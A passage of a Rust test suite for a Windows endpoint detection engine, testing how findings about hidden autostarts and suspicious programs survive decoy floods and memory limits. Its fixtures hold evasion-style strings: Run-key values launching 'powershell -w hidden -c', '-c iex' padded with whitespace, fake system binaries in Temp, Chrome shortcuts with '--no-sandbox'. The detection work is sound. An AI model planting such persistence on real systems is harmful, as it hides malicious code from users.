        if let EventKind::DefenderExclusion { suspects, .. } = &mut exclusion {
            suspects.push(super::tests::key(1));
        }
        bench.send(exclusion);
    }
    assert_eq!(bench.engine.groups.len(), 1);
    let held = bench.engine.memory.settings.bytes;
    assert!(held <= (100 * 4 + 250) * KB, "{held}");
    bench.counted_right();
}

/// A value written by the first program, as many others are, of a file of its own.
fn written(name: &str, target: &str) -> EventKind {
    let mut value = value(name, 10, target);
    if let EventKind::Autostart { suspects, .. } = &mut value {
        suspects.push(super::tests::key(1));
    }
    value
}

#[test]
fn a_value_without_a_clue_any_more_still_leads_its_program_to_the_finding() {
    for merged in [false, true] {
        let mut bench = Bench::with(limits());
        // Another finding before it, that later turns out to be the same.
        let other = r"C:\Users\u\AppData\Local\Temp\o\o.exe";
        bench.send(facts(other));
        bench.start(50, Some(60), other, "");
        let older = finding_with(&bench, 50).expect("the other finding");
        bench.start(1, Some(60), TOOL, "");
        bench.send(facts(REAL));
        let first = bench.send(written("real", REAL)).remove(0).id;
        assert_ne!(first, older);
        for index in 0..150 {
            let target = format!(r"C:\Users\u\AppData\Roaming\{index}.exe");
            bench.send(facts(&target));
            bench.send(written(&format!("v{index}"), &target));
        }
        assert_eq!(clues_about(&bench, "real"), 0);
        assert!(knows(&bench, "real"));
        if merged {
            // The program above both.
            bench.start(60, None, TOOL, "");
            assert!(!bench.engine.groups.contains_key(&first));
        }
        // Not of the family of the one that wrote it.
        bench.start(2, None, REAL, "");
        let finding = second_stage_of(&mut bench, 2);
        assert_eq!(finding.id, if merged { older } else { first });
        bench.counted_right();
    }
}

/// A real value that hides a PowerShell which runs `REAL`, an unsigned program: both its clues
/// are of the kind that the decoys have.
fn hidden_real(chars: usize, suspects: &[u32]) -> EventKind {
    EventKind::Autostart {
        change: Change::Added,
        entry: AutostartEntry {
            kind: AutostartKind::RunKey,
            location: r"HKCU\Run".into(),
            name: "real".into(),
            command: format!("powershell -w hidden -c {REAL} {}", "r".repeat(chars)),
            target: Some(WinPath::new(REAL)),
        },
        suspects: suspects.iter().copied().map(super::tests::key).collect(),
    }
}

/// Its program runs, and does something of its own.
fn real_runs(bench: &mut Bench) -> Finding {
    bench.start(700, None, REAL, "");
    second_stage_of(bench, 700)
}

/// Whether a finding goes on from an earlier one: it is the same, or takes its place, or leaves
/// it where it is because only that one can still undo the value.
fn joins(finding: &Finding, first: &Finding) -> bool {
    let rules: Vec<RuleId> = finding.clues.iter().map(|clue| clue.rule).collect();
    let left = undoes_the_value(finding).is_empty() && !undoes_the_value(first).is_empty();
    (finding.id == first.id || finding.supersedes.contains(&first.id) != left)
        && rules.contains(&RuleId::AutostartHiddenInterpreter)
        && rules.contains(&RuleId::SuspiciousPowershell)
}

#[test]
fn a_value_joins_its_program_through_a_flood_of_values_like_it() {
    // Decoys of every length, before the real one, after it, and both. Its writer is not known,
    // is one of two, or is known.
    for chars in [10, 3_900, 7_000] {
        for (before, after) in [(150, 0), (0, 150), (75, 75)] {
            for suspects in [&[][..], &[1, 2], &[1]] {
                let mut bench = Bench::with(limits());
                bench.start(1, None, TOOL, "");
                bench.start(2, None, TOOL, "");
                bench.send(facts(REAL));
                for index in 0..before {
                    bench.send(hidden_value(index, chars));
                }
                let first = bench.send(hidden_real(chars, suspects)).remove(0);
                for index in 0..after {
                    bench.send(hidden_value(before + index, chars));
                    bench.at += 100;
                }
                let finding = real_runs(&mut bench);
                let case = format!("{chars} {before} {after} {suspects:?}");
                assert!(joins(&finding, &first), "{case}");
                assert_eq!(finding.level, Level::High, "{case}");
                bench.counted_right();
            }
        }
    }
}

#[test]
fn a_finding_that_knows_who_wrote_a_value_is_not_closed_for_nothing() {
    // One of two programs wrote it: no family to join by, but the finding names them.
    let mut bench = Bench::with(limits());
    bench.start(1, None, TOOL, "");
    bench.start(2, None, TOOL, "");
    bench.send(facts(REAL));
    let first = bench.send(hidden_real(10, &[1, 2])).remove(0);
    assert_eq!(first.programs.len(), 2);
    for index in 0..150 {
        bench.send(hidden_value(index, 10));
        bench.at += 100;
    }
    let finding = real_runs(&mut bench);
    assert_eq!(finding.id, first.id);
    assert_eq!(finding.programs.len(), 4);
}

/// Closes the finding of the real value, which then waits.
fn waiting_real(bench: &mut Bench, chars: usize) -> Finding {
    bench.send(facts(REAL));
    let first = bench.send(hidden_real(chars, &[])).remove(0);
    bench.at += 25 * 60 * MINUTE;
    bench.start(600, None, TOOL, "");
    bench.start(601, None, TOOL, "");
    assert!(bench.engine.groups.is_empty());
    first
}

/// Cuts the commands of the entries that wait, as when memory is short.
fn cut_waiting(bench: &mut Bench) {
    let keys: Vec<AutostartKey> = bench.engine.autostarts.keys().copied().collect();
    for key in keys {
        bench.engine.shorten_waiting(key);
    }
}

fn command_of(bench: &Bench, name: &str) -> String {
    let mut entries = bench.engine.autostarts.values().map(|known| &known.entry);
    let entry = entries.find(|entry| entry.name == name);
    entry.expect("remembered").command.clone()
}

fn undoes_the_value(finding: &Finding) -> Vec<String> {
    let actions = finding.actions.iter();
    actions
        .filter_map(|action| match action {
            tripwarden_core::Action::RemoveAutostart(entry) => Some(entry.command.clone()),
            _ => None,
        })
        .collect()
}

#[test]
fn a_waiting_entry_keeps_an_excerpt_that_no_action_carries() {
    let mut bench = Bench::with(limits());
    let first = waiting_real(&mut bench, 7_000);
    let whole = undoes_the_value(&first);
    assert_eq!(whole.len(), 1);
    assert_eq!(command_of(&bench, "real"), whole[0], "there is room");
    cut_waiting(&mut bench);
    let excerpt = command_of(&bench, "real");
    assert!(excerpt.len() < 300, "{}", excerpt.len());
    assert!(excerpt.starts_with("powershell -w hidden -c C:"));
    bench.counted_right();
    // Found again by its program, it is shown but not undone.
    let finding = real_runs(&mut bench);
    assert!(joins(&finding, &first));
    assert!(undoes_the_value(&finding).is_empty());
    // The first one still undoes it, and stays.
    assert!(finding.supersedes.is_empty());
    // Listed again it is whole again, in the same finding, and can be undone.
    let mut again = hidden_real(7_000, &[]);
    if let EventKind::Autostart { change, .. } = &mut again {
        *change = Change::Present;
    }
    let found = bench.send(again);
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].id, finding.id);
    assert_eq!(undoes_the_value(&found[0]), whole);
    assert_eq!(found[0].supersedes, [first.id]);
    assert_eq!(command_of(&bench, "real"), whole[0]);
    assert_eq!(
        found[0].clues.len(),
        finding.clues.len(),
        "not another value"
    );
    bench.counted_right();
}

#[test]
fn a_short_command_waits_whole_and_can_be_undone() {
    let mut bench = Bench::with(limits());
    let first = waiting_real(&mut bench, 100);
    let finding = real_runs(&mut bench);
    assert!(joins(&finding, &first));
    assert_eq!(undoes_the_value(&finding), undoes_the_value(&first));
}

#[test]
fn a_value_that_says_what_the_excerpt_shows_is_another_one() {
    let mut bench = Bench::with(limits());
    waiting_real(&mut bench, 7_000);
    cut_waiting(&mut bench);
    let finding = real_runs(&mut bench);
    // Whoever knows how a command is cut writes exactly that.
    let forged = command_of(&bench, "real");
    let mut value = hidden_real(0, &[]);
    if let EventKind::Autostart { entry, .. } = &mut value {
        entry.command = forged.clone();
    }
    let found = bench.send(value).remove(0);
    assert_eq!(found.id, finding.id);
    // What it undoes is what is there now.
    assert_eq!(undoes_the_value(&found), [forged]);
}

#[test]
fn a_value_with_another_command_is_not_the_one_that_waited() {
    let mut bench = Bench::with(limits());
    waiting_real(&mut bench, 7_000);
    cut_waiting(&mut bench);
    let finding = real_runs(&mut bench);
    let found = bench.send(hidden_real(6_999, &[])).remove(0);
    let hidden = |finding: &Finding| {
        let rules = finding.clues.iter().map(|clue| clue.rule);
        rules
            .filter(|&rule| rule == RuleId::AutostartHiddenInterpreter)
            .count()
    };
    assert_eq!((hidden(&finding), hidden(&found)), (1, 2));
}

#[test]
fn an_entry_is_held_by_the_clues_there_are_about_it() {
    let mut bench = Bench::with(limits());
    let held = |bench: &Bench, name: &str| {
        let mut known = bench.engine.autostarts.values();
        let known = known.find(|known| known.entry.name == name);
        bench.engine.is_held(&known.expect("remembered").slot)
    };
    bench.send(facts(REAL));
    bench.send(hidden_real(10, &[]));
    let mut other = value("other", 10, REAL);
    if let EventKind::Autostart { change, .. } = &mut other {
        *change = Change::Present;
    }
    bench.send(other.clone());
    assert!(held(&bench, "real") && held(&bench, "other"));
    // One of its two clues leaves, then the other.
    let id = *bench.engine.groups.keys().next().expect("one finding");
    for (rule, still) in [
        (RuleId::AutostartUnsigned, true),
        (RuleId::AutostartHiddenInterpreter, false),
    ] {
        let of_real = |entry: &crate::engine::Entry| {
            entry.clue.rule == rule
                && matches!(&entry.clue.subject, Subject::Autostart(of) if of.name == "real")
        };
        let entries = bench.engine.groups[&id].entries.iter();
        let gone: Vec<bool> = entries.map(of_real).collect();
        assert_eq!(gone.iter().filter(|gone| **gone).count(), 1);
        bench.engine.remove_clues(id, gone);
        assert_eq!(held(&bench, "real"), still);
    }
    assert!(held(&bench, "other"));
    // Written again once its file has a signature, the other gets no new clue.
    let mut signed = facts(REAL);
    if let EventKind::FileFacts { facts } = &mut signed {
        facts.signature = Some(Signature::Microsoft);
    }
    bench.send(signed);
    if let EventKind::Autostart { change, .. } = &mut other {
        *change = Change::Added;
    }
    bench.send(other);
    assert!(!held(&bench, "other"));
}

#[test]
fn entries_of_open_findings_take_no_room_from_those_that_wait() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.findings = Limit {
        records: 1_000,
        bytes: 10 * MB,
    };
    waiting_real(&mut bench, 10);
    for index in 0..150 {
        bench.send(hidden_value(index, 10));
    }
    bench.at += 25 * 60 * MINUTE;
    bench.start(602, None, TOOL, "");
    bench.start(603, None, TOOL, "");
    assert!(bench.engine.groups.is_empty());
    for index in 200..350 {
        bench.send(hidden_value(index, 3_000));
    }
    assert_eq!(bench.engine.groups.len(), 150);
    assert!(bench.engine.memory.autostarts.bytes > 2 * limits().autostarts.bytes);
    assert!(knows(&bench, "real"));
    assert_eq!(bench.engine.autostarts.len(), 301);
}

#[test]
fn spaces_do_not_hide_what_a_command_does_in_its_excerpt() {
    for hidden in [
        format!("run.exe {} -c iex", " ".repeat(5_000)),
        format!("run.exe {0} -c iex {0} end", " \t".repeat(5_000)),
        format!("run.exe {} -c iex", "è".repeat(5_000)),
    ] {
        let excerpt = excerpt(&hidden, EXCERPT);
        assert!(excerpt.len() <= 256, "{}", excerpt.len());
        assert!(excerpt.starts_with("run.exe "));
        assert!(excerpt.contains("-c iex"), "{excerpt}");
        // Whatever is in it, spaces are counted once: the quick way for ordinary lines agrees.
        let words: Vec<&str> = hidden.split_whitespace().collect();
        assert_eq!(super::excerpt(&words.join(" "), EXCERPT), excerpt);
    }
}

#[test]
fn among_waiting_entries_the_lowest_level_leaves_first_then_the_oldest() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.autostarts = Limit {
        records: 300,
        bytes: 10 * MB,
    };
    bench.send(facts(SUSPECT));
    bench.send(hidden_value(0, 7_000));
    bench.send(hidden_value(1, 10));
    for index in 2..199 {
        bench.send(hidden_value(index, 10));
    }
    // Of a lower level: only its program is unsigned.
    bench.send(unsigned_value(Change::Added));
    // The newest of all, with a name that no ordinary entry has.
    let mut long = hidden_value(500, 10);
    if let EventKind::Autostart { entry, .. } = &mut long {
        entry.name = "n".repeat(2_000);
    }
    bench.send(long);
    bench.at += 25 * 60 * MINUTE;
    bench.start(600, None, TOOL, "");
    bench.start(601, None, TOOL, "");
    assert!(bench.engine.groups.is_empty());
    assert_eq!(bench.engine.autostarts.len(), 201);
    known_values(&mut bench, 1_000, 1, 10);
    bench.engine.limits.autostarts.records = 200;
    bench.engine.shed_autostarts();
    // An eighth: the decoy without a clue, the long name, the real one of a low level, and the
    // oldest.
    assert!(!knows(&bench, "decoy1000"));
    assert!(!knows(&bench, &"n".repeat(2_000)));
    assert!(!knows(&bench, "real"));
    assert!(!knows(&bench, "decoy0"));
    assert!(!knows(&bench, "decoy20"));
    assert!(knows(&bench, "decoy30"));
}

#[test]
fn as_many_entries_can_wait_as_the_limit_of_number_says() {
    // With names as long as an ordinary entry has at most, and a command of any length.
    let mut bench = Bench::with(limits());
    let mut longest = hidden_value(0, 30_000);
    if let EventKind::Autostart { entry, .. } = &mut longest {
        entry.name = "n".repeat(LONG_NAMES - entry.location.len() - 2 * POWERSHELL.len());
    }
    bench.send(longest);
    bench.at += 25 * 60 * MINUTE;
    bench.start(600, None, TOOL, "");
    bench.start(601, None, TOOL, "");
    cut_waiting(&mut bench);
    let waiting = bench.engine.autostarts.values().next().expect("it waits");
    assert_eq!((waiting.names(), waiting.dormant.len()), (LONG_NAMES, 1));
    let limit = Limits::default().autostarts;
    assert!(
        waiting.size() * limit.records <= limit.bytes,
        "{}",
        waiting.size()
    );
}

#[test]
fn every_clue_of_a_long_entry_waits() {
    for pad in [10, 600] {
        let mut bench = Bench::with(limits());
        let target = r"C:\Users\u\AppData\Local\Temp\evil\powershell.exe";
        bench.send(facts(target));
        let first = bench
            .send(EventKind::Autostart {
                change: Change::Added,
                entry: AutostartEntry {
                    kind: AutostartKind::RunKey,
                    location: r"HKCU\Run".into(),
                    name: "real".into(),
                    command: format!("{target} -w hidden -c {}", "y".repeat(pad)),
                    target: Some(WinPath::new(target)),
                },
                suspects: Vec::new(),
            })
            .remove(0);
        let rules = |finding: &Finding| -> Vec<RuleId> {
            finding.clues.iter().map(|clue| clue.rule).collect()
        };
        assert!(first.clues.len() > 1);
        bench.engine.close_group(first.id);
        bench.counted_right();
        // Twice: what came back from an excerpt waits again.
        for pid in [1, 2] {
            let started = bench.send(EventKind::ProcessStarted {
                process: super::tests::key(pid),
                parent: None,
                image: Some(WinPath::new(target)),
                command_line: None,
            });
            let [again] = &started[..] else {
                panic!("{} findings", started.len());
            };
            for rule in rules(&first) {
                assert!(rules(again).contains(&rule), "{rule:?}, {pad}, {pid}");
            }
            bench.engine.close_group(again.id);
            bench.counted_right();
        }
    }
}

#[test]
fn a_long_command_waits_whole_while_there_is_room() {
    let mut bench = Bench::with(limits());
    let first = waiting_real(&mut bench, 7_000);
    let finding = real_runs(&mut bench);
    assert_eq!(undoes_the_value(&finding), undoes_the_value(&first));
    assert_eq!(finding.supersedes, [first.id]);
    bench.counted_right();
}

#[test]
fn commands_are_cut_only_when_what_crowds_the_table_is_not_enough() {
    let mut bench = Bench::with(limits());
    waiting_real(&mut bench, 7_000);
    let whole = command_of(&bench, "real");
    // Long values without a clue, whose file is known: they leave instead.
    known_values(&mut bench, 0, 60, 9_000);
    assert_eq!(command_of(&bench, "real"), whole);
    bench.counted_right();
    // Others with a clue, that wait as it does: the lowest level is cut first, then the oldest,
    // and only as many as needed.
    let mut low = value("low", 7_000, SUSPECT);
    if let EventKind::Autostart { entry, .. } = &mut low {
        entry.command.insert_str(0, SUSPECT);
    }
    bench.send(facts(SUSPECT));
    for index in 0..25 {
        bench.send(hidden_value(1_000 + index, 7_000));
    }
    bench.send(low);
    bench.at += 25 * 60 * MINUTE;
    bench.start(610, None, TOOL, "");
    bench.start(611, None, TOOL, "");
    assert!(bench.engine.groups.is_empty());
    let cut = |bench: &Bench, name: &str| command_of(bench, name).len() < 300;
    assert!(cut(&bench, "low"));
    assert!(cut(&bench, "real"));
    assert!(!cut(&bench, "decoy1024"));
    assert_eq!(
        bench
            .engine
            .autostarts
            .values()
            .filter(|known| known.dormant.is_empty())
            .count(),
        0
    );
    assert_eq!(bench.engine.autostarts.len(), 27);
    let limit = limits().autostarts.bytes;
    let held = bench.engine.memory.autostarts.bytes;
    assert!(held <= limit && held > limit / 2, "{held}");
    bench.counted_right();
}

#[test]
fn only_waiting_commands_are_cut_and_only_over_the_limit() {
    let mut bench = Bench::with(limits());
    waiting_real(&mut bench, 7_000);
    let whole = command_of(&bench, "real");
    // Almost full, and looked at because of the number.
    let held = bench.engine.memory.autostarts.bytes;
    bench.engine.limits.autostarts.bytes = held + held / 20;
    bench.engine.shed_autostarts();
    assert_eq!(command_of(&bench, "real"), whole);
    // Entries without a clue, of a length that ordinary ones have, leave whole.
    bench.engine.limits.autostarts.bytes = limits().autostarts.bytes;
    known_values(&mut bench, 0, 300, 1_000);
    let entries = bench.engine.autostarts.values();
    let without = entries.filter(|known| known.dormant.is_empty());
    assert!(without.clone().count() > 50);
    assert!(without.clone().all(|known| known.cut.is_none()));
}

#[test]
fn what_is_remembered_of_a_text_follows_it() {
    // An excerpt that becomes whole again, and a file that turns out to be a program.
    let mut bench = Bench::with(limits());
    waiting_real(&mut bench, 7_000);
    cut_waiting(&mut bench);
    real_runs(&mut bench);
    bench.counted_right();
    bench.send(hidden_real(7_000, &[]));
    bench.counted_right();
    let imitation = r"C:\Users\u\AppData\Local\Temp\svchost.exe";
    assert_eq!(bench.send(facts(imitation)).len(), 1);
    bench.counted_right();
    bench.start(800, None, imitation, "");
    bench.counted_right();
}

#[test]
fn a_finding_that_says_the_same_is_not_returned_again_and_one_that_changes_is() {
    let mut bench = Bench::with(limits());
    bench.send(facts(REAL));
    let first = bench.send(hidden_real(7_000, &[])).remove(0);
    // Touched, with nothing changed.
    bench.engine.dirty.insert(first.id);
    assert!(bench.send(EventKind::EventsLost { count: 1 }).is_empty());
    // One character of a long text, and nothing else.
    let group = bench.engine.groups.get_mut(&first.id).expect("open");
    let Subject::Autostart(entry) = &mut group.entries[0].clue.subject else {
        panic!("a value");
    };
    entry.command.replace_range(6_000..6_001, "s");
    group.entries[0].said = super::super::Said::new(&group.entries[0].clue, &bench.engine.keys);
    bench.engine.dirty.insert(first.id);
    assert_eq!(bench.send(EventKind::EventsLost { count: 1 }).len(), 1);
}

/// A program with many above it, all with long paths, that runs a hidden PowerShell. Only the
/// last two are in what its finding shows.
fn deep_program(bench: &mut Bench, index: u32, depth: u32, chars: usize, line: &str) -> u32 {
    let first = 10_000 + index * 100;
    for level in 0..depth {
        let image = format!(r"C:\Tools\{index}\{}\{level}.exe", "d".repeat(chars));
        let parent = level.checked_sub(1).map(|above| first + above);
        bench.start(first + level, parent, &image, line);
    }
    let last = first + depth;
    bench.start(
        last,
        Some(last - 1),
        POWERSHELL,
        "powershell -w hidden -c x",
    );
    last
}

/// What the processes that findings keep really take.
fn kept_by_findings(bench: &Bench) -> usize {
    let processes = bench.engine.processes.values();
    let kept = processes.filter(|process| !process.groups.is_empty());
    kept.map(Process::size).sum()
}

#[test]
fn the_programs_above_those_of_a_finding_are_counted_in_it() {
    let mut bench = Bench::with(limits());
    for index in 0..60 {
        deep_program(&mut bench, index, 20, 1_000, "");
        // Whatever the findings keep is within their limit, and not only what they show.
        let kept = kept_by_findings(&bench);
        assert!(kept <= limits().findings.bytes, "{kept} with {index}");
    }
    assert!(bench.engine.groups.len() > 5);
    assert!(finding_with(&bench, 10_000 + 59 * 100 + 20).is_some());
    assert!(bench.engine.memory.processes.bytes <= 2 * limits().processes.bytes);
    bench.counted_right();
}

#[test]
fn the_lines_of_the_programs_above_are_cut_before_a_clue_leaves() {
    // One finding alone, longer than one may be: with the lines cut, it is not.
    let mut bench = Bench::new();
    let line = "é".repeat(1_000);
    bench.start(1, None, TOOL, "");
    let mut last = 0;
    for family in 0..20 {
        let first = 1_000 + family * 100;
        for level in 0..60 {
            let parent = if level == 0 { 1 } else { first + level - 1 };
            let image = format!(r"C:\Tools\{}\{family}\{level}.exe", "d".repeat(1_000));
            bench.start(first + level, Some(parent), &image, &line);
        }
        last = first + 60;
        bench.start(
            last,
            Some(last - 1),
            POWERSHELL,
            &format!("powershell -w hidden -c {family}"),
        );
    }
    let id = finding_with(&bench, last).expect("a finding");
    assert_eq!(bench.engine.groups[&id].entries.len(), 20);
    assert!(kept_by_findings(&bench) < 4 * MB);
    // Those that the finding shows are whole.
    assert_eq!(bench.command(last - 1), Some(2_000));
    let above = last - 10 * 100 - 2;
    assert!(bench.command(above).is_some_and(|length| length <= 256));
    bench.counted_right();
}

#[test]
fn a_line_cut_for_one_finding_is_counted_in_all_that_have_it() {
    // A shell with a long line, from which many programs are started: each has its own finding,
    // and all remember the shell. The PowerShells show it too.
    for shown in [false, true] {
        let mut bench = Bench::with(limits());
        let shell = r"C:\Windows\System32\cmd.exe";
        bench.start(1, None, shell, &"s".repeat(2_048));
        for index in 0..10 {
            if shown {
                let line = format!("powershell -w hidden -c {index}");
                bench.start(100 + index, Some(1), POWERSHELL, &line);
            } else {
                let image = format!(r"C:\Users\u\AppData\Local\Temp\{index}\p.exe");
                bench.send(facts(&image));
                bench.start(100 + index, Some(1), &image, "");
            }
        }
        assert_eq!(bench.engine.groups.len(), 10);
        let held = bench.engine.memory.findings.bytes;
        bench.engine.shorten_findings(held - 1);
        assert!(bench.command(1).is_some_and(|length| length < 300));
        bench.counted_right();
    }
}

#[test]
fn a_cut_line_says_how_many_characters_are_missing() {
    let pair = " … ";
    // As it starts, and once memory is short: characters, not bytes, and none of the sign.
    for (line, at_once, later) in [
        ("x".repeat(5_000), 5_000 - 1_280 - 512, 5_000 - 160 - 64),
        ("é".repeat(3_000), 3_000 - 640 - 256, 3_000 - 80 - 32),
        // Not cut until memory is short.
        ("x".repeat(2_000), 0, 2_000 - 160 - 64),
        (format!(" a{}b ", " ".repeat(1_000)), 0, 1_004 - 3),
        ("t.exe -a".into(), 0, 0),
        // Spaces are missing too, also when nothing else is.
        (format!(" a{}b ", " \t".repeat(1_500)), 3_004 - 3, 3_004 - 3),
        // Whoever starts the program can write the sign: it is a part of the line.
        (
            format!("x{pair}{}", "z".repeat(5_000)),
            5_004 - 1_278 - 512,
            5_004 - 158 - 64,
        ),
        (format!("x{pair}y"), 0, 0),
        // At the place where the engine would have put it.
        (
            format!("{}{pair}{}", "x".repeat(1_280), "z".repeat(512)),
            0,
            1_795 - 160 - 64,
        ),
    ] {
        let mut bench = Bench::with(limits());
        bench.start(1, None, TOOL, &line);
        let key = super::tests::key(1);
        let said = |bench: &Bench| bench.engine.program(key, false).command_omitted;
        let case = &line[..line.floor_char_boundary(20)];
        assert_eq!(said(&bench), at_once, "{case}");
        bench.engine.shorten_line(key);
        assert_eq!(said(&bench), later, "{case}");
        bench.engine.shorten_line(key);
        assert_eq!(said(&bench), later, "{case}");
        bench.counted_right();
    }
}

#[test]
fn a_cut_line_shows_its_beginning_and_its_end() {
    let line = |bench: &Bench, pid: u32| {
        let process = &bench.engine.processes[&super::tests::key(pid)];
        process.command_line.clone().expect("a line")
    };
    for hidden in [" ".repeat(5_000), " \t".repeat(200), "é".repeat(5_000)] {
        let mut bench = Bench::with(limits());
        bench.start(1, None, TOOL, &format!("t.exe {hidden} -c iex"));
        // Longer than any line is kept.
        let kept = line(&bench, 1);
        assert!(
            kept.starts_with("t.exe ") && kept.ends_with(" -c iex"),
            "{kept}"
        );
        assert!(kept.len() <= 2_048);
        // And when memory is short.
        bench.engine.shorten_line(super::tests::key(1));
        let short = line(&bench, 1);
        assert!(
            short.starts_with("t.exe ") && short.ends_with(" -c iex"),
            "{short}"
        );
        assert!(short.len() <= 256);
        assert!(!bench.engine.shorten_line(super::tests::key(1)));
        assert_eq!(line(&bench, 1), short);
        bench.counted_right();
    }
}

/// A shortcut of a browser that takes its defences away: anyone can write one, without starting
/// a program, and nobody knows which one wrote it.
fn decoy_shortcut(index: usize) -> EventKind {
    let path = format!(r"C:\Users\u\Desktop\{index}.lnk");
    EventKind::Shortcut {
        change: Change::Added,
        shortcut: tripwarden_core::BrowserShortcut {
            path: WinPath::new(path),
            target: WinPath::new(r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
            arguments: "--no-sandbox".into(),
            scope: UserScope::Machine,
        },
        suspects: Vec::new(),
    }
}

fn decoy_extension(index: usize) -> EventKind {
    EventKind::BrowserExtension {
        change: Change::Added,
        extension: tripwarden_core::BrowserExtension {
            browser: tripwarden_core::Browser::Chrome,
            id: format!("{index:032}"),
            source: tripwarden_core::ExtensionSource::Policy,
            update_url: Some("https://example.invalid/x".into()),
            scope: UserScope::Machine,
        },
        managed: Some(false),
        suspects: Vec::new(),
    }
}

#[test]
fn findings_that_need_no_program_do_not_close_one_of_a_program() {
    for (before, between) in [(200, 0), (0, 200), (100, 100)] {
        let mut bench = Bench::with(limits());
        let decoys = |bench: &mut Bench, count: usize, from: usize| {
            for index in from..from + count {
                let decoy = match index % 3 {
                    0 => decoy_shortcut(index),
                    1 => decoy_extension(index),
                    // A value that one of two programs wrote.
                    _ => {
                        let mut value = hidden_value(index, 10);
                        if let EventKind::Autostart { suspects, .. } = &mut value {
                            suspects.extend([super::tests::key(1_000), super::tests::key(1_001)]);
                        }
                        value
                    }
                };
                assert_eq!(bench.send(decoy).len(), 1);
                bench.at += 100;
            }
        };
        decoys(&mut bench, before, 0);
        let found = first_stage(&mut bench);
        decoys(&mut bench, between, 1_000);
        let finding = second_stage(&mut bench);
        let case = format!("{before} {between}");
        assert_eq!((finding.id, finding.level), (found, Level::High), "{case}");
        // Some programs among them do not do it either.
        for index in 0..10 {
            decoy_program(&mut bench, index, "");
            decoys(&mut bench, 6, 2_000 + index as usize * 6);
        }
        assert!(bench.engine.groups.contains_key(&found), "{case}");
        bench.counted_right();
    }
}

#[test]
fn a_finding_leaves_after_those_of_the_kind_that_crowds_the_table() {
    let has = |bench: &Bench, id: u64| bench.engine.groups.contains_key(&id);
    // A value of two possible writers, in a flood of shortcuts.
    let mut bench = Bench::with(limits());
    bench.start(1, None, TOOL, "");
    bench.start(2, None, TOOL, "");
    bench.send(facts(REAL));
    let value = bench.send(hidden_real(10, &[1, 2])).remove(0).id;
    let extension = bench.send(decoy_extension(0)).remove(0).id;
    let first = bench.send(decoy_shortcut(0)).remove(0).id;
    for index in 1..200 {
        bench.send(decoy_shortcut(index));
    }
    assert!(has(&bench, value) && has(&bench, extension));
    // Of the same kind the oldest leaves.
    assert!(!has(&bench, first));
    // Two kinds that grow alike shrink alike.
    for index in 1..200 {
        bench.send(decoy_extension(index));
        bench.send(decoy_shortcut(1_000 + index));
    }
    assert!(has(&bench, value));
    let of_shortcuts = |group: &&crate::engine::Group| {
        matches!(group.entries[0].clue.subject, Subject::Shortcut(_))
    };
    let shortcuts = bench.engine.groups.values().filter(of_shortcuts).count();
    assert!((15..=20).contains(&shortcuts), "{shortcuts}");
    bench.counted_right();
}

#[test]
fn programs_close_older_programs_when_they_are_the_most() {
    let mut bench = Bench::with(limits());
    let found = first_stage(&mut bench);
    for index in 0..60 {
        decoy_program(&mut bench, index, "");
    }
    assert!(!bench.engine.groups.contains_key(&found));
}

#[test]
fn a_finding_gives_up_the_programs_above_and_no_clue() {
    // Long paths, which are not cut: one family is more than half of what a finding may take.
    let mut bench = Bench::new();
    bench.start(1, None, TOOL, "");
    let mut last = 0;
    for family in 0..6 {
        let first = 1_000 + family * 100;
        for level in 0..60 {
            let parent = if level == 0 { 1 } else { first + level - 1 };
            let image = format!(r"C:\Tools\{}\{family}\{level}.exe", "d".repeat(6_000));
            bench.start(first + level, Some(parent), &image, "");
        }
        last = first + 60;
        let line = format!("powershell -w hidden -c {family}");
        bench.start(last, Some(last - 1), POWERSHELL, &line);
    }
    let id = finding_with(&bench, last).expect("a finding");
    let clues = bench.engine.groups[&id].entries.len();
    assert_eq!(clues, 6);
    let kept = kept_by_findings(&bench);
    assert!(kept < 4 * MB + MB / 2, "{kept}");
    bench.counted_right();
}

#[test]
fn whatever_a_finding_says_is_in_its_digest() {
    let mut bench = Bench::with(limits());
    let id = first_stage(&mut bench);
    let engine = &mut bench.engine;
    let finding = engine.finding(id).expect("open");
    let digest = engine.written(id, &finding).digest;
    let file = finding.programs[0].facts.clone().expect("read");
    let changes: [fn(&mut Finding, FileFacts); 5] = [
        |finding, _| finding.level = Level::High,
        |finding, _| finding.programs[0].command_line = None,
        |finding, file| finding.files.push(file),
        |finding, _| {
            finding
                .actions
                .push(tripwarden_core::Action::EnableDefender)
        },
        |finding, file| finding.proxy_programs.push(file.path),
    ];
    for change in changes {
        let mut other = finding.clone();
        change(&mut other, file.clone());
        assert_ne!(engine.written(id, &other).digest, digest);
    }
    let changes: [fn(&mut crate::engine::Entry); 3] = [
        |entry| entry.clue.weight = tripwarden_core::Weight::Strong,
        |entry| entry.clue.at.0 -= 1,
        |entry| entry.clue.change = Some(Change::Present),
    ];
    for change in changes {
        let known = engine.groups[&id].entries[0].clone();
        change(&mut engine.groups.get_mut(&id).expect("open").entries[0]);
        assert_ne!(engine.written(id, &finding).digest, digest);
        engine.groups.get_mut(&id).expect("open").entries[0] = known;
    }
    assert_eq!(engine.written(id, &finding).digest, digest);
}

#[test]
fn programs_and_the_rest_are_weighed_without_what_costs_nothing() {
    let mut bench = Bench::with(limits());
    bench.engine.limits.findings.records = 100;
    for index in 0..25 {
        decoy_program(&mut bench, index, "");
    }
    for index in 0..20 {
        bench.send(decoy_shortcut(index));
    }
    for index in 0..10 {
        bench.send(hidden_value(index, 10));
    }
    bench.engine.limits.findings.records = 40;
    bench.engine.shed_findings();
    let of = |wanted: Kind| {
        let groups = bench.engine.groups.values();
        groups
            .filter(|group| Kind::of(&group.entries) == wanted)
            .count()
    };
    // The values first, then programs until they weigh as much as the shortcuts, which are a
    // little shorter, then of both.
    assert_eq!((of(Kind::Written(1)), bench.engine.groups.len()), (0, 35));
    assert!(
        (15..=17).contains(&of(Kind::Program)),
        "{}",
        of(Kind::Program)
    );
}

#[test]
fn a_finding_with_a_program_and_something_else_took_a_program() {
    let mut bench = Bench::with(limits());
    let id = first_stage(&mut bench);
    let mut written = hidden_value(0, 10);
    if let EventKind::Autostart { suspects, .. } = &mut written {
        suspects.push(super::tests::key(1));
    }
    assert_eq!(bench.send(written)[0].id, id);
    let kind = |bench: &Bench| Kind::of(&bench.engine.groups[&id].entries);
    assert_eq!(kind(&bench), Kind::Program);
    // In whichever order they are.
    bench
        .engine
        .groups
        .get_mut(&id)
        .expect("open")
        .entries
        .reverse();
